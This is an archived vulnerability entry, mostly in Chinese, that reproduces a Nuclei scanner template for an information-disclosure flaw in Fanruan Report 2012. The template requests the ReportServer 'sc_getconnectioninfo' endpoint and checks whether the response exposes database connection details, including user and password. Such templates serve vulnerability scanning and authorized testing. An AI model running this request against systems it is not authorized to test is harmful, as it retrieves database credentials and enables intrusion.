---
title: 'fanruanoa2012-disclosure: Fanruan Report 2012 Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: Fanruan Report 2012
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fanruanoa2012-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/eD3Xuz4JWqA9w3lspWC3jk5ToDQ6qpwHF22KvWAwmCxqdowYOFxFq8vLMKRqeeO31AGFydwTr8d-i3Cx3k82ZJGLfNeWRRh4puPero5O
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fanruanoa2012-disclosure-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fanruanoa2012-disclosure.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://s4e.io/tools/fanruan-report-information-disclosure
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/all.txt
---

# fanruanoa2012-disclosure: Fanruan Report 2012 Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eD3Xuz4JWqA9w3lspWC3jk5ToDQ6qpwHF22KvWAwmCxqdowYOFxFq8vLMKRqeeO31AGFydwTr8d-i3Cx3k82ZJGLfNeWRRh4puPero5O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fanruan Report 2012
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fanruan Report 2012 has an information disclosure vulnerability, and some sensitive information can be obtained by accessing a specific URL

## PoC

```yaml
id: fanruanoa2012-disclosure

info:
  name: Fanruan Report 2012 Information Disclosure
  author: YanYun
  severity: high
  description: Fanruan Report 2012 has an information disclosure vulnerability, and some sensitive information can be obtained by accessing a specific URL
  reference:
    - http://wiki.peiqi.tech/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E5%B8%86%E8%BD%AFOA/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8%202012%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
  metadata:
    max-request: 2
  tags: oa,java,fanruan,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ReportServer?op=fr_server&cmd=sc_getconnectioninfo"
      - "{{BaseURL}}/WebReport/ReportServer?op=fr_server&cmd=sc_getconnectioninfo"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"connection"'
          - '"name"'
          - '"driver"'
          - '"password"'
          - '"url"'
          - '"user"'
        condition: and

      - type: word
        words:
          - "application/json"
        part: header
# digest: 4a0a0047304502204cef45eee84aed3b4efc76d963e3a018449d928fba58ea9f3c616c648b3c8d79022100cc3cb210ee3e2f1a5902c6149606d2dfadcc900a3ae1ce8ac93bd158e476d6cb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fanruanoa2012-disclosure-fanruan-report-2012-information-disclosure.yaml`](../../pocs/2025/2025_fanruanoa2012-disclosure-fanruan-report-2012-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fanruanoa2012-disclosure.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fanruanoa2012-disclosure-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/fanruanoa2012-disclosure.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://s4e.io/tools/fanruan-report-information-disclosure
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/all.txt
